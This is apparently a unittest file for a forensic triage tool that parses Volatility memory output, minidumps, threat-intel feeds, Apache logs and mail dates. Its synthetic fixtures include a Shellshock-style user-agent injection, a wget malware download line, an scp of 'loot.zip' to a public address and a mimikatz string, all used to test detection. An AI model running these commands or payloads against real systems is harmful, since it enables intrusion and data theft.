"""Hunt 8 (memory and network) regressions. Synthetic inputs only."""

from __future__ import annotations

import json
import os
import tempfile
import unittest
from pathlib import Path

from rapidtriage.artifacts.memory.volatility import (
    collect_volatility_output,
    infer_plugin,
    normalize_row,
)
from rapidtriage.core.timeline.detail_events import iter_artifact_detail_events


def volatility_records(name: str, payload: object) -> list:
    with tempfile.TemporaryDirectory() as tmp:
        path = Path(tmp) / name
        path.write_text(json.dumps(payload), encoding="utf-8")
        return list(collect_volatility_output(path, plugin=infer_plugin(path)))


def timeline_times(record) -> list[tuple[str, str]]:
    return [(event["timestamp"], event["timestamp_kind"]) for event in iter_artifact_detail_events(record.artifact_type, record.details)]


def evidence_indicators(text: str) -> tuple[set[tuple[str, str]], dict[str, int]]:
    """Indicators and rejected-token counts of one evidence text field."""
    from rapidtriage.core.indicators import build_indicator_summary

    with tempfile.TemporaryDirectory() as tmp:
        path = Path(tmp) / "messages.json"
        path.write_text(json.dumps({"artifacts": [{"details": {"message": text}}]}), encoding="utf-8")
        result = build_indicator_summary({"outputs": {"artifacts_messages": str(path)}})
    return {(item["type"], item["value"]) for item in result["indicators"]}, result["summary"]["rejected_token_counts"]


class Volatility2Ipv6EndpointTests(unittest.TestCase):
    """HM-01: Volatility 2 writes IPv6 endpoints as "addr:port" without brackets."""

    def test_ipv6_listener_and_loopback_peers_are_not_external(self) -> None:
        rows = {
            ":::0": normalize_row({"Proto": "TCPv6", "LocalAddr": ":::135", "ForeignAddr": ":::0", "State": "LISTENING"}, plugin="netscan"),
            "::1:5357": normalize_row({"Proto": "TCPv6", "LocalAddr": "::1:49158", "ForeignAddr": "::1:5357"}, plugin="netscan"),
            "2001:db8::7:443": normalize_row({"Proto": "TCPv6", "LocalAddr": "::1:49158", "ForeignAddr": "2001:db8::7:443"}, plugin="netscan"),
        }
        self.assertEqual(
            {key: (row["local_address"], row["foreign_address"]) for key, row in rows.items()},
            {
                ":::0": ("[::]:135", "[::]:0"),
                "::1:5357": ("[::1]:49158", "[::1]:5357"),
                "2001:db8::7:443": ("[::1]:49158", "[2001:db8::7]:443"),
            },
        )
        self.assertNotIn("external-network-connection", rows[":::0"]["risk_flags"])
        self.assertNotIn("external-network-connection", rows["::1:5357"]["risk_flags"])
        self.assertIn("external-network-connection", rows["2001:db8::7:443"]["risk_flags"])

    def test_udp_wildcard_and_ipv4_endpoints_are_kept(self) -> None:
        row = normalize_row({"LocalAddr": "10.0.0.5:49160", "ForeignAddr": "*:*"}, plugin="netscan")
        self.assertEqual((row["local_address"], row["foreign_address"]), ("10.0.0.5:49160", "*:*"))


class VolatilityTimesTests(unittest.TestCase):
    """HM-02: Volatility process start/exit and socket creation times reach the timeline."""

    def test_volatility3_process_and_socket_times_are_events(self) -> None:
        (process,) = volatility_records(
            "windows.pslist.json",
            [{"PID": 4100, "PPID": 3200, "ImageFileName": "powershell.exe", "CreateTime": "2024-03-01T09:15:00+00:00", "ExitTime": "2024-03-01T09:20:00+00:00"}],
        )
        (socket,) = volatility_records(
            "windows.netscan.json",
            [{"Proto": "TCPv4", "LocalAddr": "10.0.0.5", "LocalPort": 51512, "ForeignAddr": "203.0.113.10", "ForeignPort": 443, "PID": 4100, "Created": "2024-03-01T09:16:00+00:00"}],
        )
        self.assertEqual(timeline_times(process), [("2024-03-01T09:15:00+00:00", "created"), ("2024-03-01T09:20:00+00:00", "ended")])
        self.assertEqual(timeline_times(socket), [("2024-03-01T09:16:00+00:00", "created")])

    def test_volatility2_times_and_missing_times(self) -> None:
        export = {
            "columns": ["Offset(P)", "Name", "PID", "PPID", "PDB", "Time created", "Time exited"],
            "rows": [
                ["0x3e4e5ee0", "cmd.exe", 1880, 1640, "0x1", "2024-03-01 09:15:00 UTC+0000", ""],
                ["0x3e4e5f00", "Idle", 0, 0, "0x2", "1601-01-01 00:00:00 UTC+0000", None],
            ],
        }
        cmd, idle = volatility_records("psscan.json", export)
        self.assertEqual(timeline_times(cmd), [("2024-03-01T09:15:00+00:00", "created")])
        self.assertEqual((idle.details["created_at"], idle.details["exited_at"], timeline_times(idle)), ("", "", []))


class MinidumpStreamPastEndTests(unittest.TestCase):
    """HM-03: a stream that points past the end of the file costs that stream only."""

    def test_header_time_and_pid_survive_an_exception_stream_past_eof(self) -> None:
        import struct

        from rapidtriage.artifacts.memory.dump_record import (
            collect_memory_dump_indicators,
        )

        streams = [(15, 24, 0x40), (6, 168, 0x10000)]
        data = bytearray(struct.pack("<4sIIIIIQ", b"MDMP", 0xA793, len(streams), 0x20, 0, 1_700_000_000, 0))
        for kind, size, rva in streams:
            data += struct.pack("<III", kind, size, rva)
        data += b"\0" * (0x40 - len(data))
        data += struct.pack("<IIIIII", 24, 0x3, 4242, 1_699_990_000, 1, 2)
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "app.dmp"
            path.write_bytes(bytes(data))
            record = collect_memory_dump_indicators(path)
        details = record.details
        self.assertEqual((details["dump_time"], details["pid"]), ("2023-11-14T22:13:20+00:00", 4242))
        self.assertEqual(details["minidump"]["unreadable_streams"], [{"type": 6, "name": "Exception", "rva": 0x10000, "size": 168}])
        self.assertNotIn("exception", details["minidump"])
        self.assertIn("minidump-stream-unreadable", details["risk_flags"])
        self.assertIn("2023-11-14T22:13:20+00:00", [time for time, _kind in timeline_times(record)])


class UnreadableMemoryDumpTests(unittest.TestCase):
    """HM-04: a dump that cannot be read is not reported as scanned with nothing found."""

    @unittest.skipIf(not hasattr(os, "geteuid") or os.geteuid() == 0, "root reads a mode-000 file")
    def test_unopenable_dump_is_an_unreadable_source_row(self) -> None:
        from rapidtriage.artifacts.memory.dump_record import (
            collect_memory_dump_indicators,
        )

        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "memdump.raw"
            path.write_bytes(b"\0" * 4096 + b"mimikatz http://203.0.113.7/x\0")
            path.chmod(0)
            try:
                record = collect_memory_dump_indicators(path)
            finally:
                path.chmod(0o644)
        self.assertEqual(record.artifact_type, "collection-error")
        self.assertEqual((record.details["reason"], record.details["collection_status"]), ("unreadable", "unreadable-partial"))
        self.assertNotIn("triage_recommendation", record.details)

    def test_read_error_during_the_scan_is_stated(self) -> None:
        import errno
        from unittest.mock import patch

        from rapidtriage.artifacts.memory import dump_scan
        from rapidtriage.artifacts.memory.dump_record import (
            collect_memory_dump_indicators,
        )

        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "memdump.raw"
            path.write_bytes(b"\0" * 4096)
            with patch.object(dump_scan, "collect_memory_pivots", side_effect=OSError(errno.EIO, "Input/output error")):
                details = collect_memory_dump_indicators(path).details
        self.assertEqual(details["read_errors"], ["Input/output error"])
        self.assertIn("memory-dump-read-error", details["risk_flags"])
        self.assertTrue(details["scan_truncated"])
        self.assertFalse(details["triage_recommendation"].startswith("No high-value"))


class AddressAfterAtSignTests(unittest.TestCase):
    """HM-05: a public address after "@" (ssh/scp target, credentials in a URL) is an indicator."""

    def test_ssh_and_scp_targets_are_ip_indicators(self) -> None:
        found, _rejected = evidence_indicators("ssh root@45.33.32.156\nscp loot.zip admin@93.184.216.34:/tmp/\nnpm i left-pad@1.2.3.4")
        ips = {value for kind, value in found if kind == "ip"}
        self.assertEqual(ips, {"45.33.32.156", "93.184.216.34"})


class RuleDateOfMappedTimeTests(unittest.TestCase):
    """HM-06: a date condition reads the time the timeline takes from the row (sent_at of a mail)."""

    def test_dated_rule_matches_a_mail_by_its_sent_time(self) -> None:
        from rapidtriage.core.rules import annotate_artifacts_payload, parse_rule_set

        rules = parse_rule_set(
            Path("rules.json"),
            json.dumps([
                {"id": "dated", "domain": "evil-example.net", "date": {"after": "2024-02-29T00:00:00+00:00", "before": "2024-03-01T23:59:59+00:00"}},
                {"id": "too-late", "domain": "evil-example.net", "date": {"after": "2024-03-02T00:00:00+00:00"}},
                {"id": "undated", "domain": "evil-example.net"},
            ]),
        )
        payload = {"artifacts": [{"artifact_type": "email-message", "path": "a.eml", "details": {"sent_at": "2024-02-29T23:30:00+00:00", "body_preview": "http://pay.evil-example.net/x"}}]}
        annotate_artifacts_payload(payload, rules)
        self.assertEqual(sorted(payload["artifacts"][0]["matched_rules"]), ["dated", "undated"])


class PercentEncodedUrlTests(unittest.TestCase):
    """HM-07: lower-case percent-encoding after "%" is no printf conversion."""

    def test_encoded_urls_are_kept_and_templates_dropped(self) -> None:
        from rapidtriage.core.indicators.tokens import url_indicator_status

        for url in ("https://evil.example/%d0%bf%d1%80.exe", "https://evil.example/%u0441md.aspx", "https://evil.example/a%5cb"):
            with self.subTest(url=url):
                self.assertEqual(url_indicator_status(url), "accept")
        for url in ("http://evil.example/jk?c=%u", "https://evil.example/%s/x", "https://evil.example/id=%d&x=1"):
            with self.subTest(url=url):
                self.assertEqual(url_indicator_status(url), "format-template")


class UrlWithParenthesesTests(unittest.TestCase):
    """HM-08: a pair of parentheses in a URL path is part of the URL; a URL in parentheses ends before them."""

    def test_parenthesised_paths_stay_whole(self) -> None:
        found, _rejected = evidence_indicators(
            "wget https://evil.example/invoice(1).exe\n(see https://evil.example/plain) and https://wiki.example/Foo_(bar)."
        )
        urls = {value for kind, value in found if kind == "url"}
        self.assertEqual(urls, {"https://evil.example/invoice(1).exe", "https://evil.example/plain", "https://wiki.example/Foo_(bar)"})

    def test_worker_spans_are_extended_the_same_way(self) -> None:
        from collections import Counter

        from rapidtriage.core.indicators.extraction import collect_indicators_from_text

        text = "wget https://evil.example/invoice(1).exe"
        accumulator: dict = {}
        collect_indicators_from_text(text, accumulator, source={}, max_sources_per_indicator=5, rejections=Counter(), spans=[(0, 5, 33)])
        self.assertIn(("url", "https://evil.example/invoice(1).exe"), {(item["type"], item["value"]) for item in accumulator.values()})


class TextFeedLineTests(unittest.TestCase):
    """HM-09: CIDR, hosts-file and commented lines of a text TI feed are read as what they hold."""

    def test_range_hosts_line_and_comment(self) -> None:
        from rapidtriage.core.indicators.ti_feeds import (
            load_ti_feeds,
            lookup_ti_enrichment,
        )

        with tempfile.TemporaryDirectory() as tmp:
            feed = Path(tmp) / "feed.txt"
            feed.write_text("45.33.32.0/24\n0.0.0.0 evil-hosts.example other-hosts.example\nc2.example # cobalt strike\nhttps://evil.example/a#frag\nnot a host\n", encoding="utf-8")
            feeds, (source,) = load_ti_feeds([feed])

        def matched_on(kind: str, value: str) -> str | None:
            hit = lookup_ti_enrichment({"type": kind, "value": value}, feeds)
            return None if hit is None else str(hit["matched_on"])

        self.assertEqual(matched_on("ip", "45.33.32.156"), "cidr-range")
        self.assertIsNone(matched_on("ip", "45.33.33.156"))
        for name in ("evil-hosts.example", "other-hosts.example", "c2.example"):
            with self.subTest(name=name):
                self.assertEqual(matched_on("domain", name), "exact")
        self.assertEqual(matched_on("url", "https://evil.example/a#frag"), "exact")
        self.assertIsNone(matched_on("ip", "0.0.0.0"))
        self.assertEqual((source["indicator_count"], source["skipped_value_count"]), (5, 1))
        self.assertEqual(source["skipped_value_samples"], ["not"])


class DuplicateFeedValueTests(unittest.TestCase):
    """HM-10: a value in two feeds keeps both listings and says that they disagree."""

    def test_second_feed_does_not_replace_the_first(self) -> None:
        from rapidtriage.core.indicators.ti_feeds import (
            load_ti_feeds,
            lookup_ti_enrichment,
        )

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "a.csv").write_text("type,value,classification\ndomain,dup.example,malicious-c2\ndomain,same.example,c2\n", encoding="utf-8")
            (root / "b.csv").write_text("type,value,classification\ndomain,dup.example,benign-cdn\ndomain,same.example,c2\n", encoding="utf-8")
            feeds, _sources = load_ti_feeds([root / "a.csv", root / "b.csv"])
        hit = lookup_ti_enrichment({"type": "domain", "value": "dup.example"}, feeds)
        self.assertEqual((hit["classification"], hit["feed_name"], hit["feed_conflict"]), ("malicious-c2", "a.csv", True))
        self.assertEqual([(row["classification"], row["feed_name"]) for row in hit["other_feed_rows"]], [("benign-cdn", "b.csv")])
        same = lookup_ti_enrichment({"type": "domain", "value": "same.example"}, feeds)
        self.assertEqual((same["feed_conflict"], [row["feed_name"] for row in same["other_feed_rows"]]), (False, ["b.csv"]))


class VolatilityEncodingTests(unittest.TestCase):
    """HM-11: Volatility JSON written by PowerShell (UTF-8 with a mark, UTF-16) is read."""

    def test_bom_and_utf16_exports_give_rows(self) -> None:
        rows = [{"PID": 4100, "PPID": 3200, "ImageFileName": "powershell.exe"}, {"PID": 4200, "PPID": 4100, "ImageFileName": "cmd.exe"}]
        whole = json.dumps(rows)
        lines = "\r\n".join(json.dumps(row) for row in rows) + "\r\n"
        for name, data in (
            ("bom.windows.pslist.json", b"\xef\xbb\xbf" + whole.encode()),
            ("utf16.windows.pslist.json", whole.encode("utf-16")),
            ("utf16le.windows.pslist.json", whole.encode("utf-16-le")),
            ("bom.windows.pslist.jsonl", b"\xef\xbb\xbf" + lines.encode()),
            ("utf16.windows.pslist.jsonl", lines.encode("utf-16")),
        ):
            with self.subTest(name=name), tempfile.TemporaryDirectory() as tmp:
                path = Path(tmp) / name
                path.write_bytes(data)
                records = list(collect_volatility_output(path, plugin="pslist"))
                self.assertEqual([(record.artifact_type, record.details["pid"]) for record in records], [("memory-process", "4100"), ("memory-process", "4200")])


class VolatilityPluginAndColumnTests(unittest.TestCase):
    """HM-12: windows.netstat rows, the COMM process name and the Volatility 2 Offset(P) are read."""

    def test_netstat_export_gives_network_rows(self) -> None:
        row = {"Offset": 1, "Proto": "TCPv4", "LocalAddr": "10.0.0.5", "LocalPort": 50000, "ForeignAddr": "203.0.113.10", "ForeignPort": 443, "State": "ESTABLISHED", "PID": 4100, "Owner": "powershell.exe"}
        (record,) = volatility_records("windows.netstat.json", [row])
        self.assertEqual((record.artifact_type, record.details["source_plugin"]), ("memory-network", "netstat"))
        self.assertEqual(record.details["foreign_address"], "203.0.113.10:443")
        self.assertIn("external-network-connection", record.details["risk_flags"])

    def test_linux_process_name_and_volatility2_physical_offset(self) -> None:
        linux = normalize_row({"OFFSET (V)": "0xffff8880", "PID": 1337, "TID": 1337, "PPID": 1, "COMM": "kworker_evil"}, plugin="pslist")
        self.assertEqual((linux["process_name"], linux["process_key"], linux["offset"]), ("kworker_evil", "1337:kworker_evil", "0xffff8880"))
        vol2 = normalize_row({"Offset(P)": "0x3e4e5ee0", "Name": "cmd.exe", "PID": 1880, "PPID": 1640}, plugin="psscan")
        self.assertEqual(vol2["offset"], "0x3e4e5ee0")


class MemorySearchQueryTests(unittest.TestCase):
    """HM-13: only a search engine's result page (or an AI prompt) is a search query in memory."""

    def test_query_fields_of_other_sites_are_no_search(self) -> None:
        from rapidtriage.artifacts.memory.dump_record import build_memory_dump_flags
        from rapidtriage.artifacts.memory.web_urls import classify_memory_url

        blog = classify_memory_url("https://blog.example.com/?p=4512")
        self.assertEqual((blog["categories"], blog["query_terms"]), (["web-url"], []))
        self.assertEqual(classify_memory_url("https://notgoogle.example/landing")["categories"], ["web-url"])
        pivots = [{"type": "url", "value": "https://blog.example.com/?p=4512", "evidence_strength": "triage", "classification": blog}]
        self.assertNotIn("search-query-url-candidate", build_memory_dump_flags(pivots=pivots, file_size=1, scan_ranges=[(0, 1)]))

        google = classify_memory_url("https://www.google.co.kr/search?q=secret+plan")
        self.assertEqual(google["categories"], ["search-engine", "search-query", "web-url"])
        self.assertEqual([(term["parameter"], term["value_preview"]) for term in google["query_terms"]], [("q", "secret plan")])
        yahoo = classify_memory_url("https://search.yahoo.com/search?p=lock")
        self.assertEqual([term["value_preview"] for term in yahoo["query_terms"]], ["lock"])
        self.assertIn("search-query", classify_memory_url("https://chatgpt.com/?q=forensics")["categories"])


class LongMemoryUrlTests(unittest.TestCase):
    """HM-14: a URL longer than the pivot bound is marked cut, with the length seen."""

    def test_cut_url_says_so_in_both_encodings(self) -> None:
        from rapidtriage.artifacts.memory.dump_scan import collect_memory_pivots

        url = "https://cdn.example.com/track?" + "a" * 260 + "&id=VICTIM42"
        short = "https://cdn.example.com/short?id=1"
        for name, encode in (("ansi", lambda text: text.encode()), ("utf-16", lambda text: text.encode("utf-16-le"))):
            with self.subTest(encoding=name):
                pivots: list = []
                collect_memory_pivots(b"\0" * 16 + encode(url) + b"\0" * 16 + encode(short) + b"\0" * 16, 0, pivots, set())
                by_start = {pivot["value"][:30]: pivot for pivot in pivots if pivot["type"] == "url"}
                cut, whole = by_start[url[:30]], by_start[short[:30]]
                self.assertTrue(url.startswith(cut["value"]) and len(cut["value"]) < len(url))
                self.assertEqual((cut["value_truncated"], cut["source_length"], cut["source_length_is_minimum"]), (True, len(url), False))
                self.assertNotIn("value_truncated", whole)


class ApacheEscapedQuoteTests(unittest.TestCase):
    """HM-15: an escaped quote inside a quoted Apache field does not end it."""

    def test_user_agent_with_escaped_quotes_is_whole(self) -> None:
        from rapidtriage.artifacts.windows.system.web_logs import (
            normalized_request_uri,
            parse_apache_combined_line,
            web_request_risk_flags,
        )

        user_agent = 'Mozilla/5.0 \\"x\\" () { :; }; /bin/bash -c powershell whoami \\\\'
        line = f'203.0.113.9 - - [01/Mar/2024:10:00:00 +0900] "GET /index.php HTTP/1.1" 200 512 "https://ref.example/\\"q" "{user_agent}"'
        row = parse_apache_combined_line(line)
        self.assertEqual((row["referer"], row["user_agent"], row["status"]), ('https://ref.example/\\"q', user_agent, "200"))
        self.assertEqual(sorted(web_request_risk_flags(row, normalized_request_uri(row))), ["powershell", "shell", "whoami"])
        plain = parse_apache_combined_line('10.0.0.1 - bob [01/Mar/2024:10:00:00 +0900] "POST /a HTTP/1.1" 404 - "-" "curl/8.0"')
        self.assertEqual((plain["user"], plain["protocol"], plain["size"], plain["user_agent"]), ("bob", "HTTP/1.1", "-", "curl/8.0"))


class MailZoneMinutesTests(unittest.TestCase):
    """HM-16: a mail Date zone that names no offset (+0960, -0075) leaves the clock without a zone."""

    def test_impossible_zone_is_unknown(self) -> None:
        from rapidtriage.artifacts.email.message_parts import email_date_to_utc

        for value, expected in (
            ("Fri, 1 Mar 2024 08:30:00 +0960", "2024-03-01T08:30:00"),
            ("Fri, 1 Mar 2024 08:30:00 -0075", "2024-03-01T08:30:00"),
            ("Fri, 1 Mar 2024 08:30 +0960 (KST)", "2024-03-01T08:30:00"),
            ("Fri, 1 Mar 2024 08:30:00 +0900", "2024-02-29T23:30:00+00:00"),
            ("Fri, 1 Mar 2024 08:30:00 -0000", "2024-03-01T08:30:00+00:00"),
        ):
            with self.subTest(value=value):
                self.assertEqual(email_date_to_utc(value), expected)


class LocalIpv6PeerTests(unittest.TestCase):
    """HM-17: unique-local IPv6 and IPv4-mapped private peers are local."""

    def test_unique_local_and_mapped_private_peers(self) -> None:
        from rapidtriage.artifacts.memory.volatility import is_local_address

        for value in ("[fd12:3456:789a::5]:445", "[::ffff:192.168.1.10]:445", "[::ffff:127.0.0.1]:8080", "::ffff:10.0.0.5", "fc00::1"):
            with self.subTest(value=value):
                self.assertTrue(is_local_address(value))
        for value in ("[::ffff:203.0.113.10]:443", "[2001:db8::5]:445", "fe00::1"):
            with self.subTest(value=value):
                self.assertFalse(is_local_address(value))


if __name__ == "__main__":
    unittest.main()
